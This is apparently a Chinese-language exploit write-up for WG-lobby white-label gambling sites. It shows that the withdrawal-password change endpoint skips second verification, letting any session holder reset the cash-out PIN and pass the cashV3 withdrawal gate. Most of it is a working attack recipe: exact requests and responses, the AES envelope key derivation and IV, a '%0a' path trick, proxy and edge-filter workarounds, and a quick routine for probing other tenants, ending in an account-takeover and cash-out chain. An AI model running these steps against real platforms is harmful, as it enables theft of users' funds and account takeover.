# WG-lobby 白标盘 siteCode=2012：modifyWithdrawPass 的 secondVerify 完全不被解析，新 pin 真实落库并穿过 cashV3 出金密码闸门

## 0. 一句话结论
`POST /hall/api/member/user/security/modifyWithdrawPass` 在 siteCode=2012 上，**第二次及以后**修改提现密码时对 `secondVerify` 不做任何校验：

- 整段省略 → `code=1`
- `secondVerify: {}` → `code=1`
- `{"type":6,"loginPass":"<明显错误的登录密码>"}` → `code=1`
- `type` 填 1 / 8（非登录密码类型）→ `code=1`
- 连字段名写错 → `code=1`

并且新 `withdrawPass` **真实写入服务端**（换新 session 仍验得出、旧 pin 回 423）。该新 pin 立刻成为出金授权凭据：`cashV3` 用它提交会**穿过密码校验**，错 pin 才回 423。

即：任何持有该 2012 会员会话者（会话窃取 / XSS / 共享设备 / 自铸账号），**无需旧提现密码、也无需登录密码二次验证**即可重置出金密码并授权提现。同租户的 `changePass` 同样零校验（另条记录），意味着单个会话可同时接管登录密码与出金密码两个因子。

## 1. 前置
- 目标为 WG-lobby 系白标盘：`/hall/api/*` 网关、`siteCode` 区分租户、AES-128-CBC `chipher` 信封、rolldown/Vite 前端。
- `/hall/api` 可达即可，**不必走租户自有前端**：2012 后端可由同族网关门面（本例 1387 租户门面）只靠 `siteCode: 2012` 头路由过去。
- 需要一个 **siteCode=2012 的真实会员会话**：
  - 自铸：`POST /hall/api/member/register%0a`（k1 信封，`accountType:2`，零验证码）→ `data.userInfos.session_key` + `data.userId`；
  - 或正常 `login` / `getFastLogin` 兑换链取得会话。
- 会话请求头：
  ```
  siteCode: 2012
  currency: USDT
  token: <session_key>
  x-data-mode: chipher
  x-version: 9
  platformType: 5
  device: <设备 uuid>
  devicetype: 3
  x-behavior: 2
  x-object-id: {"uid":"<uid>"}
  ```
- 信封：`k2 = md5(session_key + uid)[:16]`，`AES-128-CBC`，IV `5421698523412578`，明文 JSON → base64；响应用同一 key 解密。
- **代理陷阱**：`requests` 必须 `trust_env=False`、`curl` 必须 `--noproxy '*'`，否则代理页会造出假 200（本类目标最常见误判）。
- 只在自控账号上操作；提现密码是出金因子，改完记录在案。

## 2. 复现（6 步，顺序固定）

### ① 首设提现密码：无任何二次验证
```
POST /hall/api/member/user/security/modifyWithdrawPass
headers: 上述会话头
body:   <envelope_k2({"withdrawPass":"246802"})>
```
```
HTTP 200
{"code":1,"msg":"返回成功","data":{}}
```

### ② 首设真实落库（排除"接口空实现"）
```
POST /hall/api/finance/certify/verifyWithdrawalPasswordV2
body:   <envelope_k2({"withdrawalPassword":"246802"})>
```
```
HTTP 200
{"code":1,"data":{"key":"6e9af754-1353-4ea7-bacd-f11afce89226"}}
```
`data.key` 即 withdrawalUUID，是出金链上的一次性凭据。

### ③ 核心：第二次修改，完全省略 secondVerify
```
POST /hall/api/member/user/security/modifyWithdrawPass
body:   <envelope_k2({"withdrawPass":"135790"})>      # 第二次修改，无旧 pin、无 secondVerify
```
```
HTTP 200
{"code":1,"msg":"返回成功","data":{}}
```
同法把 `secondVerify` 换成 `{}`、`{"type":6,"loginPass":"TotallyWrong!"}`、`{"type":1,...}`、`{"type":8,...}`、或错字段名，**全部 `code=1`**。
（只有把 `secondVerify` 传成字符串时会回 `2006`，说明服务端甚至不期待这个字段是对象。）

### ④ 位移证明：新 pin 生效、旧 pin 失效
```
POST /hall/api/finance/certify/verifyWithdrawalPasswordV2
body: <envelope_k2({"withdrawalPassword":"135790"})>   # 新 pin
→ HTTP 200 {"code":1,"data":{"key":"76e5bdeb-…"}}

同接口 {"withdrawalPassword":"246802"}                # 旧 pin
→ HTTP 200 {"code":423,"msg":"提现密码错误，请重新输入"}
```

### ⑤ 持久化证明：换新会话仍可见
```
重新 POST /hall/api/member/login%0a 取得新 session_key（用登录密码，非 pin）
# 新 session 下发：
POST /hall/api/finance/certify/verifyWithdrawalPasswordV2 {"withdrawalPassword":"222333"} → data.key
POST /hall/api/member/user/security/modifyWithdrawPass {"withdrawPass":"777888"}          → code=1
POST /hall/api/finance/certify/verifyWithdrawalPasswordV2 {"withdrawalPassword":"777888"} → data.key
POST /hall/api/finance/certify/verifyWithdrawalPasswordV2 {"withdrawalPassword":"222333"} → code=423
```
说明是服务端 DB 落库，不是会话内缓存。

### ⑥ 关键：新 pin 直接穿过 cashV3 出金密码闸门
```
POST /hall/api/finance/certify/cashV3
body: <envelope_k2({"id":"1","money":"1","isWallet":false,
                    "passwd":"777888","accountType":1,
                    "twoStepVerifyInfo":null,"authVerify":{}})>
```
```
正确新 pin → HTTP 200 {"code":0,"msg":"银行卡转账提现未开放"}
错 pin     → HTTP 200 {"code":423,"msg":"提现密码错误，请重新输入"}
省略 passwd → HTTP 200 {"code":41050,...}（参数异常）
```
`code=0 + "银行卡转账提现未开放"` 是**渠道关闭**的业务拒绝，不是密码错误——即密码闸门已被穿过；差分对照（错 pin 必 423）排除了"cashV3 根本不校验密码"。

## 3. 判据（必须同时成立）
| # | 观测 | 结论 |
|---|---|---|
| 1 | ③ 在已有 pin 的账号上，省略 / 空对象 / 错 loginPass / 错 type 全部 `code=1` | 写路径完全不解析 secondVerify |
| 2 | ④ 新 pin 换出 `data.key`、旧 pin `423/4105423` | 密码字段真实位移 |
| 3 | ⑤ 换新 session 后结果一致 | DB 持久化，非会话内存 |
| 4 | ⑥ cashV3 新 pin 回 `code=0 渠道未开放`、错 pin 回 `423` | 无校验改掉的 pin 立刻成为出金授权凭据 |

只有 ③ 成功不能定性，必须 ④+⑤ 证明落库，再用 ⑥ 证明它真能过出金闸门。

## 4. 阳性/阴性对照（判型速记）
| 对照 | 结果 | 含义 |
|---|---|---|
| 2012 `actionVerify {info_type:8,type:6,loginPass:"WrongPass1!"}` | `4021「登录密码错误」` | 服务端**有**登录密码校验能力 |
| 2012 `modifyWithdrawPass` 各种 secondVerify 变体 | `code=1` | 写路径**未调用**该校验 |
| 1863 同接口二次设置省略 secondVerify | `1247` | 该租户已修 |
| 1863 同接口错 loginPass | `4021` | 该租户保留校验 |
| 1579 `modifyWithdrawPass` 错 loginPass | `4021` | 保留校验，别继续投入 |

> 打同族新租户：先发一发「二次修改 + 省略 secondVerify」，回 `1247/4021` 就别投入；回 `code=1` 再走上面 6 步。

## 5. 与既有条目的关系
- `wg-lobby-modifywithdrawpass-secondverify-loginpass-not-valid`（siteCode=2186）：证明"错 loginPass 仍成功"，判据停在 `verifyWithdrawalPasswordV2`。
- `wg-lobby-modifywithdrawpass-no-old-pin-verifywithdrawpass-fa`（siteCode=1619）：证明"不校验旧 pin + verify fail-open"。
- `wg-lobby-2012-changepass-secondverify-omit-session-rotation`（siteCode=2012）：同租户的**登录密码**同型缺陷。
- 本条是 **2012 租户的提现密码实例**，新增三点独立证据：`secondVerify` 整个对象被忽略（不止值不比对，空对象/错 type/错字段名都收）、跨会话 DB 持久化、以及 **cashV3 出金闸门差分穿透**（端到端影响，不再只是"能改 pin"）。

## 6. 影响链
会话泄露 / 自铸账号 → `modifyWithdrawPass` 无校验重置出金 pin → `verifyWithdrawalPasswordV2` 取 withdrawalUUID →（若需）`bindCrypto` 改绑自有出金地址 → `cashV3` 出金。
旧提现密码与登录密码二次验证**都不再是门槛**。与同租户 `changePass` 组合时，单个会话可把登录密码与出金密码一并接管。

## 7. 失败时常见原因
| 现象 | 原因 / 处置 |
|---|---|
| `1001` / 未登录 / data 空 | k2 算错（必须 `md5(session_key+uid)[:16]`）、`token` 与 `x-object-id.uid` 不匹配、缺 `x-version` |
| 响应 88B 且 `code≠1` | 字段名错：本租户正文键是驼峰 `withdrawPass`（2186 等租户是下划线 `withdraw_pass`）；`secondVerify` 必须是对象 |
| 回 `2006` | `secondVerify` 传成了字符串 |
| 回 `1247` / `4021` | 该租户已修（对照 1863），本条不适用 |
| ③ 成功但 ④ 无位移 | 请求被边缘拦成假 200 / 打到了别的租户：确认 `siteCode`/`currency` 与 `x-version`，必要时敏感路径尾部加 `%0a` |
| cashV3 回别的码 | 先看 `passwd` 填错是否仍回 `423`：仍 423 说明闸门在，只是渠道/币种/账号类型不同；不 423 则要重新判定 |
| 假 200 / 代理页 | 走了系统代理：`trust_env=False` / `--noproxy '*'` |

## 8. 边界
- 只在 siteCode=2012 实测，其它租户按第 4 节两发判型自行复测。
- **不构成跨账号写入**：A 号会话配 `x-object-id:{"uid":"<B 号 uid>"}` 仍落 A 号的 pin。
- 无会话时被 `2006` 拒绝，所以是"会话即接管"，不是未授权。
- 仅自控账号操作，改一次不回滚；客户/无关资产名已去除。